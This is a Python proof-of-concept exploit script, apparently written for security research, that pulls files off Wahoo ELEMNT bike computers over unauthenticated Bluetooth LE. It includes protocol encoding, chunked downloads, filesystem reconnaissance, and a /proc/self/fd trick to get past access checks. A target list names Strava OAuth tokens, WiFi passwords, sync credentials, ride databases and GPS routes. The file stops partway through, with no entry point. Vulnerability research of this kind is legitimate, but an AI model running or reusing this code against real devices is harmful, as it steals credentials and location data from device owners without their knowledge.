#!/usr/bin/env -S uv run --script
# /// script
# requires-python = ">=3.10"
# dependencies = ["bleak"]
# ///
"""
poc_ble_exfil_v2.py — Wahoo ELEMNT


Usage:
  uv run poc_ble_exfil_v2.py -t F7:C7:C4:D9:BB:AC -o ./loot_v2
  uv run poc_ble_exfil_v2.py -t F7:C7:C4:D9:BB:AC -o ./loot_v2 -c creds,databases
  uv run poc_ble_exfil_v2.py -t F7:C7:C4:D9:BB:AC --scan-fds
  uv run poc_ble_exfil_v2.py -t F7:C7:C4:D9:BB:AC --retry-denied

"""

import argparse
import asyncio
import json
import struct
import sys
import time
from pathlib import Path

try:
    from bleak import BleakClient, BleakScanner
except ImportError:
    print("ERROR: bleak required. Install: pip install bleak", file=sys.stderr)
    sys.exit(1)


# ── BLE constants ────────────────────────────────────────────────────────────

WAHOO_UUID_FMT = "A026{:04X}-0A7D-4AB3-97FA-F1500F9FEB8B"
CHAR_FILE = WAHOO_UUID_FMT.format(0xE036)
ELEMNT_PREFIXES = ("ELEMNT", "WAHOO ELEMNT", "BOLT", "ROAM", "ACE")

BLOB_HDR = 3
DEFAULT_MPS = 20

OP_GET_FILE_INFOS_REQ      = 1
OP_GET_FILE_INFOS_REQ_LAST = 2
OP_GET_FILE_INFOS_RSP      = 3
OP_FILE_INFOS              = 4
OP_FILE_INFOS_LAST         = 5
OP_START_REQ               = 6
OP_START_REQ_LAST          = 7
OP_START_RSP               = 8
OP_STOP                    = 9
OP_FILE_DATA               = 10
OP_FILE_DATA_LAST          = 11

FLAG_PULL     = 0x01
FLAG_ZIP      = 0x02
FLAG_PULL_ZIP = 0x03

RESULT_NAMES = {
    0: "SUCCESS", 1: "FILE_NOT_FOUND", 2: "BUSY", 3: "INVALID_OFFSET",
    4: "FILE_ACCESS_ERROR", 5: "OFFSET_AT_END", 6: "INVALID_FILE",
    7: "COMPRESS_FAIL", 8: "UNSPECIFIED",
}

# Observed BLE transfer arithmetic: MTU=237, 234B payload per notification
# Max 18 packets per transfer = 4096B cap
TRANSFER_CAP = 4096
PKT_PAYLOAD = 234

DEBUG = False


# ── Protocol encoding ────────────────────────────────────────────────────────

def _blob_pkts(data, req_id, mid_op, last_op, mps=DEFAULT_MPS):
    max_pl = mps - BLOB_HDR
    pkts, off, seq = [], 0, 0
    while off < len(data):
        chunk = data[off:off + max_pl]
        off += len(chunk)
        op = last_op if off >= len(data) else mid_op
        pkts.append(bytes([op, req_id & 0xFF, seq & 0xFF]) + chunk)
        seq = (seq + 1) & 0xFF
    if not pkts:
        pkts.append(bytes([last_op, req_id & 0xFF, 0]))
    return pkts


def _transfer_req(req_id, path, offset=0, flags=FLAG_PULL):
    buf = bytearray([0x00, flags & 0xFF])
    buf.extend(path.encode("utf-8"))
    buf.append(0x00)
    buf.extend(struct.pack("<I", offset))
    return _blob_pkts(bytes(buf), req_id, OP_START_REQ, OP_START_REQ_LAST)


def _list_req(req_id, path, depth=1):
    buf = bytearray([0x00, 0x03, 0x00])
    buf.extend(path.encode("utf-8"))
    buf.append(0x00)
    buf.append(depth & 0xFF)
    return _blob_pkts(bytes(buf), req_id, OP_GET_FILE_INFOS_REQ, OP_GET_FILE_INFOS_REQ_LAST)


def _stop(req_id):
    return bytes([OP_STOP, req_id & 0xFF])


# ── BLE session ──────────────────────────────────────────────────────────────

class Session:
    def __init__(self, client):
        self.client = client
        self._notifs = []
        self._ev = asyncio.Event()
        self._req_id = 1
        self.observed_payload = None

    def _next_req(self):
        r = self._req_id
        self._req_id = (self._req_id + 1) & 0xFF
        if self._req_id == 0:
            self._req_id = 1
        return r

    async def start(self):
        def handler(_, data):
            raw = bytes(data)
            if self.observed_payload is None and raw[0] == OP_FILE_DATA and len(raw) > 20:
                self.observed_payload = len(raw) - BLOB_HDR
            if DEBUG:
                op_name = {8: "RSP", 10: "DATA", 11: "DATA_LAST", 9: "STOP"}.get(raw[0], f"op{raw[0]}")
                print(f"      [rx] {op_name} len={len(raw)}")
            self._notifs.append(raw)
            self._ev.set()
        await self.client.start_notify(CHAR_FILE, handler)
        await asyncio.sleep(0.3)

    async def _send(self, pkts, delay=0.05):
        for p in pkts:
            await self.client.write_gatt_char(CHAR_FILE, p, response=True)
            await asyncio.sleep(delay)

    async def _collect(self, timeout=30.0, gap_timeout=5.0):
        """
        Collect notifications until FILE_DATA_LAST/STOP or silence.

        Drains already-buffered notifications before waiting, so packets
        that arrived during _send() aren't missed.  gap_timeout is 5s
        (was 3s in v1) to catch the device's 3-4s pause between the
        17th and 18th notification packets.
        """
        result = []
        deadline = time.time() + timeout
        processed = 0
        while time.time() < deadline:
            if len(self._notifs) > processed:
                new = self._notifs[processed:]
                processed = len(self._notifs)
                result.extend(new)
                for pkt in new:
                    if pkt[0] in (OP_FILE_DATA_LAST, OP_STOP):
                        return result
                continue
            self._ev.clear()
            remaining = deadline - time.time()
            if remaining <= 0:
                break
            try:
                await asyncio.wait_for(
                    self._ev.wait(),
                    timeout=min(gap_timeout, remaining),
                )
            except asyncio.TimeoutError:
                if len(self._notifs) == processed:
                    break
        return result

    async def _pull_single(self, path, offset=0, flags=FLAG_PULL, timeout=30.0, gap_timeout=5.0):
        """
        Single PULL transfer at given offset. Returns (content, file_size, result_str, data_available).
        """
        self._notifs.clear()
        self._ev.clear()

        req_id = self._next_req()
        pkts = _transfer_req(req_id, path, offset=offset, flags=flags)
        await self._send(pkts)

        resp = await self._collect(timeout=timeout, gap_timeout=gap_timeout)

        content = b""
        file_size = 0
        result_str = "NO_RESPONSE"
        data_available = False

        for raw in resp:
            if raw[0] == OP_START_RSP and len(raw) >= 11:
                custom = raw[3:]
                result_str = RESULT_NAMES.get(custom[2], f"UNK_{custom[2]}")
                data_available = (custom[3] == 0x00)
                file_size = struct.unpack_from("<I", custom, 4)[0]
                if DEBUG:
                    print(f"      [rsp] result={result_str} data_avail={data_available} file_size={file_size}")
            elif raw[0] in (OP_FILE_DATA, OP_FILE_DATA_LAST):
                content += raw[3:]

        await self.client.write_gatt_char(CHAR_FILE, _stop(req_id), response=True)
        await asyncio.sleep(0.3)

        return content, file_size, result_str, data_available

    async def pull_full(self, path, timeout_per_chunk=30.0, max_size=10*1024*1024):
        """
        Full file download with offset-based chunking past the 4096B transfer cap.

        Strategy:
          1. First PULL at offset=0 — get up to 4096B and the file_size from RSP
          2. Continue PULLs at increasing offsets until file_size reached or OFFSET_AT_END
          3. Short chunks (< TRANSFER_CAP) mid-file trigger a retry at the same offset
             with increased gap timeout — the device may pause between notification
             bursts on random-access reads at higher offsets
          4. Empty chunks mid-file are retried up to 3 times with backoff
        """
        full_content = b""
        file_size = 0
        result_str = "NO_RESPONSE"
        data_available = False
        offset = 0
        chunk_num = 0
        empty_retries = 0
        MAX_EMPTY_RETRIES = 3

        while offset < max_size:
            gap = 5.0 + (chunk_num * 0.5)  # adaptive: later chunks get more patience
            gap = min(gap, 15.0)

            chunk, fsize, rstr, davail = await self._pull_single(
                path, offset=offset, timeout=timeout_per_chunk, gap_timeout=gap,
            )

            if chunk_num == 0:
                file_size = fsize
                result_str = rstr
                data_available = davail

            if not chunk:
                if rstr == "OFFSET_AT_END":
                    if DEBUG:
                        print(f"      [done] OFFSET_AT_END at offset={offset}")
                    break
                if rstr in ("FILE_NOT_FOUND", "FILE_ACCESS_ERROR", "INVALID_FILE"):
                    break
                if rstr == "INVALID_OFFSET" and offset > 0:
                    break
                if chunk_num == 0:
                    return b"", file_size, result_str, data_available

                # Mid-file empty chunk — retry with backoff
                empty_retries += 1
                if empty_retries > MAX_EMPTY_RETRIES:
                    if DEBUG:
                        print(f"      [abort] {MAX_EMPTY_RETRIES} empty retries at offset={offset}")
                    break
                backoff = 2.0 * empty_retries
                if DEBUG:
                    print(f"      [retry {empty_retries}/{MAX_EMPTY_RETRIES}] empty chunk at offset={offset}, backoff={backoff}s")
                await asyncio.sleep(backoff)
                continue

            empty_retries = 0  # reset on success
            full_content += chunk
            offset += len(chunk)
            chunk_num += 1

            if DEBUG:
                pct = f" ({offset*100//file_size}%)" if file_size else ""
                print(f"      [chunk {chunk_num}] got {len(chunk)}B, total={offset}B{pct}")

            # Short chunk but we know there's more — the gap timeout fired mid-burst.
            # DON'T break. The next PULL at the new offset will pick up where we left off.
            if file_size and offset >= file_size:
                break

            # Only treat a short chunk as "done" when file_size is unknown
            if not file_size and len(chunk) < TRANSFER_CAP:
                break

            inter_chunk = 0.5 if len(chunk) >= TRANSFER_CAP else 1.0
            await asyncio.sleep(inter_chunk)

        return full_content, file_size, result_str, data_available

    async def pull_full_with_zip_fallback(self, path, timeout=30.0):
        """
        Try standard PULL first. If the file hits the 4096B cap and offset-based
        continuation fails, retry with FLAG_ZIP to get compressed transfer.
        """
        content, fsize, rstr, davail = await self.pull_full(path, timeout_per_chunk=timeout)

        if content and len(content) >= TRANSFER_CAP and fsize and len(content) < fsize:
            if DEBUG:
                print(f"    [zip-fallback] Standard PULL got {len(content)}B of {fsize}B, trying compressed...")
            self._notifs.clear()
            self._ev.clear()

            req_id = self._next_req()
            pkts = _transfer_req(req_id, path, offset=0, flags=FLAG_PULL_ZIP)
            await self._send(pkts)
            resp = await self._collect(timeout=timeout, gap_timeout=5.0)

            zip_content = b""
            zip_result = "NO_RESPONSE"
            for raw in resp:
                if raw[0] == OP_START_RSP and len(raw) >= 11:
                    zip_result = RESULT_NAMES.get(raw[3:][2], "UNK")
                elif raw[0] in (OP_FILE_DATA, OP_FILE_DATA_LAST):
                    zip_content += raw[3:]

            await self.client.write_gatt_char(CHAR_FILE, _stop(req_id), response=True)
            await asyncio.sleep(0.3)

            if zip_content and zip_result != "COMPRESS_FAIL":
                import gzip, io
                try:
                    decompressed = gzip.decompress(zip_content)
                    if len(decompressed) > len(content):
                        if DEBUG:
                            print(f"    [zip-fallback] Decompressed {len(zip_content)}B → {len(decompressed)}B")
                        return decompressed, fsize, rstr, davail
                except Exception:
                    pass

        return content, fsize, rstr, davail

    async def list_dir(self, path, timeout=15.0):
        """List a directory via GetFileInfos. Returns list of (type, name, size)."""
        self._notifs.clear()
        self._ev.clear()

        req_id = self._next_req()
        await self._send(_list_req(req_id, path))
        raw_pkts = await self._collect(timeout=timeout, gap_timeout=5.0)

        fragments = []
        for raw in raw_pkts:
            if raw[0] in (OP_FILE_INFOS, OP_FILE_INFOS_LAST):
                fragments.append((raw[2], raw[3:]))

        if not fragments:
            return []

        fragments.sort(key=lambda x: x[0])
        combined = b"".join(p for _, p in fragments)
        if len(combined) < 4:
            return []

        pos = 3
        try:
            null_idx = combined.index(b"\x00", pos)
        except ValueError:
            return []
        pos = null_idx + 1

        if pos + 2 > len(combined):
            return []
        pos += 2  # entry_count

        entries = []
        while pos < len(combined):
            flags = combined[pos]; pos += 1
            is_file = bool(flags & 0x01)
            has_md5 = bool(flags & 0x02)
            has_crc32 = bool(flags & 0x04)

            try:
                ne = combined.index(b"\x00", pos)
            except ValueError:
                break
            name = combined[pos:ne].decode("utf-8", errors="replace")
            pos = ne + 1

            if pos + 4 > len(combined):
                break
            pos += 4  # timestamp

            if has_md5:
                try:
                    md5_end = combined.index(b"\x00", pos)
                    pos = md5_end + 1
                except ValueError:
                    break
            if has_crc32:
                if pos + 4 > len(combined):
                    break
                pos += 4

            if pos + 4 > len(combined):
                break
            size = struct.unpack_from("<I", combined, pos)[0]
            pos += 4

            entries.append(("FILE" if is_file else "DIR", name, size))
        if not entries and len(combined) > 10:
            print(f"      [!] listing data ({len(combined)}B) but 0 entries parsed")
            if DEBUG:
                print(f"      [hex] {combined[:80].hex()}")
        return entries

    async def verify_exists(self, path):
        """
        Check if a file exists by listing its parent directory.
        Returns (exists: bool, reported_size: int).
        """
        parent = "/".join(path.rstrip("/").split("/")[:-1]) + "/"
        name = path.rstrip("/").split("/")[-1]

        entries = await self.list_dir(parent, timeout=10.0)
        for etype, ename, esize in entries:
            if ename == name:
                return True, esize
        return False, 0

    async def scan_open_fds(self, max_fd=128):
        """
        Scan /proc/self/fd/ to discover open file descriptors.
        The BLE service holds FDs to files it has open, including ones that may
        not be readable by path. Reading via /proc/self/fd/N bypasses path-based
        access checks if the process already holds the FD.

        Returns list of (fd_num, size, content_preview).
        """
        results = []

        # Try listing /proc/self/fd/ first
        entries = await self.list_dir("/proc/self/fd/", timeout=10.0)
        if entries:
            fds = [(int(name), size) for etype, name, size in entries
                   if name.isdigit() and etype == "FILE"]
            print(f"    [fd-scan] Found {len(fds)} open FDs via directory listing")
        else:
            print(f"    [fd-scan] Directory listing failed, probing FDs 0-{max_fd}")
            fds = [(i, 0) for i in range(max_fd)]

        for fd_num, listed_size in fds:
            fd_path = f"/proc/self/fd/{fd_num}"
            content, fsize, result, davail = await self._pull_single(
                fd_path, offset=0, timeout=10.0,
            )
            if content and len(content) > 0:
                results.append((fd_num, len(content), fsize, content[:64]))
            await asyncio.sleep(0.3)

        return results

    async def walk_dir(self, root, max_depth=4, max_entries=5000,
                       skip_names=None, _print=True):
        """DFS directory walk. Returns list of entry dicts."""
        if skip_names is None:
            skip_names = {"cache", "code_cache", "lib", "oat", "app_webview", "maps"}

        found = []

        async def _walk(dir_path, depth):
            if len(found) >= max_entries:
                return
            entries = await self.list_dir(dir_path, timeout=15.0)
            entries.sort(key=lambda e: (0 if e[0] == "DIR" else 1, e[1]))

            for etype, name, size in entries:
                if len(found) >= max_entries:
                    break
                full_path = dir_path.rstrip("/") + "/" + name
                found.append({
                    "depth": depth, "type": etype,
                    "path": full_path, "name": name, "size": size,
                })
                if _print:
                    indent = "    " + "  " * depth
                    if etype == "DIR":
                        print(f"{indent}{name}/")
                    else:
                        print(f"{indent}{name}  ({size:,d}B)")

                if etype == "DIR" and depth < max_depth and name not in skip_names:
                    await _walk(full_path + "/", depth + 1)

            await asyncio.sleep(0.2)

        await _walk(root, 0)

        if len(found) >= max_entries:
            print(f"    ... (hit {max_entries} entry limit)")

        return found


# ── Target catalog ───────────────────────────────────────────────────────────

WAHOO_DATA = "/data/data/com.wahoofitness.bolt"
WAHOO_PREFS = f"{WAHOO_DATA}/shared_prefs"
LAUNCHER_DATA = "/data/data/com.wahoofitness.boltlauncher2"

# Categories use either "files" (hardcoded paths) or "dirs" (dynamically enumerated).
# dirs entries: (directory_path, file_glob_or_None, description_template)
TARGETS = {
    "databases": {
        "desc": "SQLite databases (ride history, user data, analytics)",
        "files": [
            (f"{WAHOO_DATA}/databases/BoltApp.sqlite", "Main app DB — rides, settings, user data"),
            (f"{WAHOO_DATA}/databases/BoltApp.sqlite-wal", "DB write-ahead log (uncommitted data)"),
            (f"{WAHOO_DATA}/databases/com.microsoft.appcenter.persistence", "AppCenter analytics DB"),
            (f"{WAHOO_DATA}/databases/com.microsoft.appcenter.persistence-wal", "AppCenter WAL"),
        ],
    },
    "creds": {
        "desc": "Credentials, tokens, API keys",
        "files": [
            (f"{WAHOO_PREFS}/StravaAthlete.xml", "Strava OAuth tokens + athlete data"),
            (f"{WAHOO_PREFS}/BWifiManager.xml", "WiFi SSIDs + passwords"),
            (f"{WAHOO_PREFS}/ShareSiteDataStore-21.xml", "Share site auth tokens (21)"),
            (f"{WAHOO_PREFS}/ShareSiteDataStore-8.xml", "Share site auth tokens (8)"),
            (f"{WAHOO_PREFS}/AppCenter.xml", "AppCenter analytics config"),
            (f"{WAHOO_PREFS}/StdCloudWorkoutSyncManager.xml", "Cloud workout sync creds"),
            (f"{WAHOO_PREFS}/StdCloudRouteSyncManager.xml", "Cloud route sync creds"),
            (f"{WAHOO_PREFS}/StdCloudDevicesSyncManager.xml", "Cloud device sync creds"),
            (f"{WAHOO_PREFS}/RouteSyncManager.xml", "Route sync state/tokens"),
            (f"{WAHOO_PREFS}/SegmentSyncManager.xml", "Strava segments sync"),
            (f"{WAHOO_PREFS}/StdSegmentProviderStrava.xml", "Strava segment provider"),
            (f"{WAHOO_PREFS}/StdAnalyticsManager.xml", "Analytics manager config"),
        ],
    },
    "config": {
        "desc": "Device + app configuration",
        "files": [
            (f"{WAHOO_PREFS}/BCfgManager-Bolt.xml", "BOLT device config (25KB)"),
            (f"{WAHOO_PREFS}/StdCfgManager.xml", "Standard config (21KB)"),
            (f"{WAHOO_PREFS}/BCfgManager-Comp.xml", "Companion config"),
            (f"{WAHOO_PREFS}/BApplication.xml", "App settings"),
            (f"{WAHOO_PREFS}/BMapManager.xml", "Map manager config"),
            (f"{WAHOO_PREFS}/BNotifManager.xml", "Notification config"),
            (f"{WAHOO_PREFS}/BUpgradeManagerApp.xml", "Upgrade manager"),
            (f"{WAHOO_PREFS}/HardwareConnectorCfg.xml", "Hardware connector config"),
            (f"{WAHOO_PREFS}/StdFeaturePrefs.xml", "Feature flags"),
            (f"{WAHOO_PREFS}/StdMigrationManager.xml", "Migration state"),
            (f"{WAHOO_PREFS}/StdPlanManager.xml", "Plan manager config"),
            (f"{WAHOO_PREFS}/StdSyncManager-StdPlanManager.xml", "Plan sync config"),
            (f"{WAHOO_PREFS}/BAGpsEpoManager.xml", "GPS EPO config"),
        ],
    },
    "sensors": {
        "desc": "Paired sensors + BLE device info",
        "files": [
            (f"{WAHOO_PREFS}/BSensorStore-Ids.xml", "Sensor ID store"),
            (f"{WAHOO_PREFS}/BSensorStore-CpSets.xml", "Sensor CP sets"),
            (f"{WAHOO_PREFS}/BBtleManager.xml", "BTLE manager config"),
            (f"{WAHOO_PREFS}/BAAngiManager-AngiSensors.xml", "Angi crash detection sensors"),
            (f"{WAHOO_PREFS}/StdSensorProfileManager-ProfileList.xml", "Sensor profiles"),
        ],
    },
    "identity": {
        "desc": "Device identity + factory info",
        "files": [
            ("/sdcard/factory/serial_number.txt", "Device serial number"),
            ("/sdcard/factory/system_info.txt", "System information"),
            (f"{WAHOO_DATA}/files/ShareSiteDataStore", "Share site data store"),
        ],
    },
    "logs": {
        "desc": "Application logs",
        "dirs": [
            (f"{WAHOO_DATA}/files/logs/ready/", None, "Ready log"),
            (f"{WAHOO_DATA}/files/logs/tmp/", None, "App log"),
        ],
    },
    "routes": {
        "desc": "User navigation routes — FIT files with GPS waypoints",
        "dirs": [
            (f"{WAHOO_DATA}/files/routes/12/", ".fit", "Route FIT (UUID)"),
            (f"{WAHOO_DATA}/files/routes/8/", ".fit", "Route FIT (numeric)"),
            (f"{WAHOO_DATA}/files/routes/FID1192/", ".fit", "Route FIT (FID)"),
        ],
    },
    "gnss": {
        "desc": "GNSS ephemeris data",
        "files": [
            ("/sdcard/.gnss/lle_14day/sonylle.sfat", "GNSS 14-day ephemeris"),
            ("/sdcard/.gnss/lle_3day/sonylle.sfat", "GNSS 3-day ephemeris"),
            ("/sdcard/cfg_GPSDevice_LogNmea", "NMEA logging flag"),
        ],
    },
    "firmware": {
        "desc": "Firmware image + APK components",
        "files": [
            ("/sdcard/system_update_elemnt/17081/BoltApp", "Full firmware image (36MB)"),
            (f"{WAHOO_DATA}/files/apk_update/AndroidManifest.xml", "APK manifest"),
            (f"{WAHOO_DATA}/files/apk_update/kotlin-tooling-metadata.json", "Kotlin metadata"),
        ],
    },
    "plans": {
        "desc": "Workout/training plans",
        "dirs": [
            (f"{WAHOO_DATA}/files/plans/0/", ".plan", "Workout plan"),
        ],
    },
}


# ── Scanner ──────────────────────────────────────────────────────────────────

async def scan(timeout=15.0):
    print(f"[*] Scanning for Wahoo ELEMNT ({timeout}s)...")
    found = None
    def cb(dev, adv):
        nonlocal found
        name = adv.local_name or dev.name or ""
        if any(name.upper().startswith(p) for p in ELEMNT_PREFIXES):
            print(f"    [+] {name}  {dev.address}  RSSI={adv.rssi}")
            if not found:
                found = dev.address
    sc = BleakScanner(detection_callback=cb)
    await sc.start()
    await asyncio.sleep(timeout)
    await sc.stop()
    return found


# ── Path strategies ──────────────────────────────────────────────────────────

def path_variants(path):
    """Generate path variants to try for accessing a file."""
    yield path
    yield f"/proc/self/root{path}"


# ── Main ─────────────────────────────────────────────────────────────────────

def list_targets():
    total = 0
    for cat, info in TARGETS.items():
        n = len(info.get("files", []))
        ndirs = len(info.get("dirs", []))
        total += n
        extra = f" + {ndirs} dirs (dynamic)" if ndirs else ""
        print(f"  {cat:12s}  {n:3d} files{extra}  {info['desc']}")
    print(f"  {'TOTAL':12s}  {total:3d} files + dynamic directories")


RECON_ROOTS = [
    ("/data/data/com.wahoofitness.bolt/", "Wahoo app data"),
    ("/data/media/0/", "Shared media"),
    ("/data/data/com.wahoofitness.boltlauncher2/", "Launcher data"),
    ("/sdcard/", "SD card alias"),
]


async def recon(args):
    """Filesystem recon — walk directories to map file layout."""
    global DEBUG
    DEBUG = args.debug

    target = args.target or args.target_flag
    if not target:
        target = await scan()
        if not target:
            print("[-] No device found. Use --target")
            sys.exit(1)

    outdir = Path(args.outdir)
    outdir.mkdir(parents=True, exist_ok=True)

    print(f"""
{'='*72}
  Wahoo ELEMNT — BLE Filesystem Reconnaissance
  AUTHORIZED SECURITY TESTING ONLY
{'='*72}

  Roots:  {len(RECON_ROOTS)}
  Depth:  {args.recon_depth}
  Max:    {args.recon_max} entries per root
  Output: {outdir.resolve()}
""")

    print(f"[*] Connecting to {target}...")
    client = BleakClient(target, timeout=15.0)
    try:
        await client.connect()
        mtu = client.mtu_size
        print(f"    [+] Connected (MTU={mtu}{'  <- bleak default' if mtu <= 23 else ''})")
    except Exception as e:
        print(f"    [-] Connection failed: {e}")
        sys.exit(1)

    session = Session(client)
    await session.start()

    all_entries = []

    try:
        for root, desc in RECON_ROOTS:
            print(f"\n{'='*72}")
            print(f"  {desc}: {root}")
            print(f"{'='*72}")

            entries = await session.walk_dir(
                root,
                max_depth=args.recon_depth,
                max_entries=args.recon_max,
            )

            if not entries:
                print(f"    (empty or inaccessible)")

            all_entries.extend(entries)

        files = [e for e in all_entries if e["type"] == "FILE"]
        dirs = [e for e in all_entries if e["type"] == "DIR"]

        print(f"\n{'='*72}")
        print(f"  RECON SUMMARY")
        print(f"{'='*72}")
        print(f"  Directories: {len(dirs)}")
        print(f"  Files:       {len(files)}")
        print(f"  Total size:  {sum(e['size'] for e in files):,d} bytes")

        fit_files = [e for e in files if e["name"].lower().endswith(".fit")]
        db_files = [e for e in files
                    if any(e["name"].endswith(s)
                           for s in (".db", ".db-wal", ".db-shm", ".db-journal", ".sqlite"))]

        if fit_files:
            print(f"\n  FIT ride files ({len(fit_files)}):")
            for e in sorted(fit_files, key=lambda x: x["name"]):
                print(f"    {e['path']}  ({e['size']:,d}B)")
        else:
            print(f"\n  No .fit ride files found")

        if db_files:
            print(f"\n  Database files ({len(db_files)}):")
            for e in sorted(db_files, key=lambda x: x["path"]):
                print(f"    {e['path']}  ({e['size']:,d}B)")
        else:
            print(f"\n  No database files found")

        recon_path = outdir / "recon_map.json"
        recon_path.write_text(json.dumps({
            "target": target,
            "timestamp": time.strftime("%Y-%m-%dT%H:%M:%S"),
            "roots": [r for r, _ in RECON_ROOTS],
            "max_depth": args.recon_depth,
            "entries": all_entries,
        }, indent=2))
        print(f"\n  Saved: {recon_path}")

    finally:
        print(f"\n[*] Disconnecting...")
        await client.disconnect()
        print(f"    [+] Done")


async def run(args):
    global DEBUG
    DEBUG = args.debug

    cats = [c.strip() for c in args.categories.split(",")] if args.categories else list(TARGETS.keys())
    for c in cats:
        if c not in TARGETS:
            print(f"[-] Unknown category: {c}. Available: {', '.join(TARGETS.keys())}")
            sys.exit(1)

    file_list = []
    pending_dirs = []
    for cat in cats:
        for path, desc in TARGETS[cat].get("files", []):
            file_list.append((cat, path, desc))
        for dir_entry in TARGETS[cat].get("dirs", []):
            pending_dirs.append((cat, dir_entry))

    outdir = Path(args.outdir)
    outdir.mkdir(parents=True, exist_ok=True)

    print(f"""
{'='*72}
  Wahoo ELEMNT — Unauthenticated BLE Data Exfiltration v2
  AUTHORIZED SECURITY TESTING ONLY
{'='*72}

  Improvements over v1:
    - Offset-based chunked downloads past 4096B transfer cap
    - 5s inter-packet gap (vs 3s) to recover final 234B packet
    - Compressed transfer (FLAG_ZIP) fallback for large files
    - /proc/self/fd/ scan for permission-denied files
    - Retry with backoff for NO_RESPONSE files

  Categories: {', '.join(cats)}
  Static files: {len(file_list)}
  Dirs to scan: {len(pending_dirs)}
  Output:     {outdir.resolve()}
  Scan FDs:   {args.scan_fds}
  Retry denied: {args.retry_denied}
  Debug:      {args.debug}
""")

    target = args.target or args.target_flag
    if not target:
        target = await scan()
        if not target:
            print("[-] No device found. Use --target")
            sys.exit(1)

    print(f"[*] Connecting to {target}...")
    client = BleakClient(target, timeout=15.0)
    try:
        await client.connect()
        mtu = client.mtu_size
        print(f"    [+] Connected (MTU={mtu}{'  ← bleak default, will detect actual' if mtu <= 23 else ''})")
        effective_payload = mtu - 3  # ATT overhead
        print(f"    [+] Effective payload per notification: {effective_payload}B")
        print(f"    [+] Expected transfer cap: ~{effective_payload * 18}B ({effective_payload}B * 18 pkts)")
    except Exception as e:
        print(f"    [-] Connection failed: {e}")
        sys.exit(1)

    session = Session(client)
    await session.start()

    results = []
    stats = {"ok": 0, "ok_full": 0, "ok_truncated": 0, "denied": 0, "empty": 0, "bytes": 0}
    denied_files = []

    try:
        # ── Phase 0: Discover files in dynamic directories ─────────────
        if pending_dirs:
            print(f"\n{'='*72}")
            print(f"  PHASE 0: Directory enumeration ({len(pending_dirs)} directories)")
            print(f"{'='*72}\n")

            seen_paths = {p for _, p, _ in file_list}

            for cat, (dir_path, suffix_or_prefix, desc_template) in pending_dirs:
                print(f"  [{cat:10s}] listing {dir_path}", end="", flush=True)
                entries = await session.list_dir(dir_path, timeout=15.0)
                files_found = []
                for etype, name, size in entries:
                    if etype != "FILE":
                        continue
                    if suffix_or_prefix:
                        if suffix_or_prefix.startswith("."):
                            if not name.endswith(suffix_or_prefix):
                                continue
                        else:
                            if not name.startswith(suffix_or_prefix):
                                continue
                    full_path = dir_path.rstrip("/") + "/" + name
                    if full_path not in seen_paths:
                        files_found.append((full_path, name, size))
                        seen_paths.add(full_path)

                if files_found:
                    print(f"  → {len(files_found)} files")
                    for full_path, name, size in files_found:
                        file_list.append((cat, full_path, f"{desc_template}: {name}"))
                        if DEBUG:
                            print(f"    + {name} ({size:,d}B)")
                elif entries:
                    total_files = sum(1 for t, _, _ in entries if t == "FILE")
                    if suffix_or_prefix:
                        print(f"  → 0/{total_files} files match '{suffix_or_prefix}'")
                    else:
                        print(f"  → 0 files in listing ({total_files} entries)")
                else:
                    print(f"  → empty or inaccessible")

                await asyncio.sleep(0.5)

            print(f"\n  Total targets after discovery: {len(file_list)}")

            if session.observed_payload and session.observed_payload != (mtu - 3):
                print(f"    [+] Actual payload: {session.observed_payload}B (MTU≈{session.observed_payload + BLOB_HDR + 3})")
                print(f"    [+] Actual transfer cap: ~{session.observed_payload * 18}B")

        # ── Phase 1: Pull all target files ──────────────────────────────
        print(f"\n{'='*72}")
        print(f"  PHASE 1: File exfiltration ({len(file_list)} targets)")
        print(f"{'='*72}\n")

        for i, (cat, filepath, desc) in enumerate(file_list):
            pct = (i / len(file_list)) * 100
            short = filepath.split("/")[-1][:45]
            print(f"[{pct:5.1f}%] [{cat:10s}] {short}", end="", flush=True)

            content = b""
            used_path = filepath
            file_size = 0

            for attempt_path in path_variants(filepath):
                content, fsize, result, data_avail = await session.pull_full_with_zip_fallback(
                    attempt_path, timeout=args.timeout,
                )
                if content:
                    used_path = attempt_path
                    file_size = fsize
                    if fsize and fsize > TRANSFER_CAP:
                        chunks = (len(content) + TRANSFER_CAP - 1) // TRANSFER_CAP
                        expected = (fsize + TRANSFER_CAP - 1) // TRANSFER_CAP
                        print(f" [{chunks}/{expected}ch]", end="", flush=True)
                    break

            if content:
                rel = filepath.lstrip("/")
                out_path = outdir / rel
                out_path.parent.mkdir(parents=True, exist_ok=True)
                out_path.write_bytes(content)

                truncated = file_size and len(content) < file_size
                chunks_used = (len(content) + TRANSFER_CAP - 1) // TRANSFER_CAP if content else 0

                stats["ok"] += 1
                stats["bytes"] += len(content)
                if truncated:
                    stats["ok_truncated"] += 1
                    print(f"  {len(content):>7,d}B TRUNC({len(content)}/{file_size})")
                else:
                    stats["ok_full"] += 1
                    chunks_note = f" [{chunks_used}ch]" if chunks_used > 1 else ""
                    print(f"  {len(content):>7,d}B OK{chunks_note}")

                results.append({
                    "category": cat,
                    "path": filepath,
                    "used_path": used_path,
                    "desc": desc,
                    "size": len(content),
                    "file_size": file_size,
                    "truncated": truncated,
                    "chunks": chunks_used,
                    "status": "ok",
                })
            else:
                stats["denied"] += 1
                print(f"  DENIED ({result})")
                denied_files.append((cat, filepath, desc, result))
                results.append({
                    "category": cat,
                    "path": filepath,
                    "desc": desc,
                    "size": 0,
                    "status": "denied",
                    "result": result,
                })

            await asyncio.sleep(args.delay)

        # ── Phase 2: FD scan for denied files ───────────────────────────
        fd_recovered = []
        if args.scan_fds and denied_files:
            print(f"\n{'='*72}")
            print(f"  PHASE 2: /proc/self/fd/ scan ({len(denied_files)} denied files)")
            print(f"{'='*72}\n")

            fd_results = await session.scan_open_fds(max_fd=args.max_fd)
            if fd_results:
                print(f"\n    [fd-scan] {len(fd_results)} readable FDs found:")
                for fd_num, size, fsize, preview in fd_results:
                    hex_preview = preview[:16].hex()
                    print(f"      fd={fd_num:3d}  {size:>8,d}B  fsize={fsize}  hex={hex_preview}")

                    out_path = outdir / f"proc_self_fd/{fd_num}.bin"
                    out_path.parent.mkdir(parents=True, exist_ok=True)

                    full_content, _, _, _ = await session.pull_full(
                        f"/proc/self/fd/{fd_num}",
                        timeout_per_chunk=args.timeout,
                    )
                    if full_content:
                        out_path.write_bytes(full_content)
                        fd_recovered.append((fd_num, len(full_content)))
                        print(f"        → saved {len(full_content):,d}B to {out_path}")

                    await asyncio.sleep(0.5)
            else:
                print("    [fd-scan] No readable FDs found")

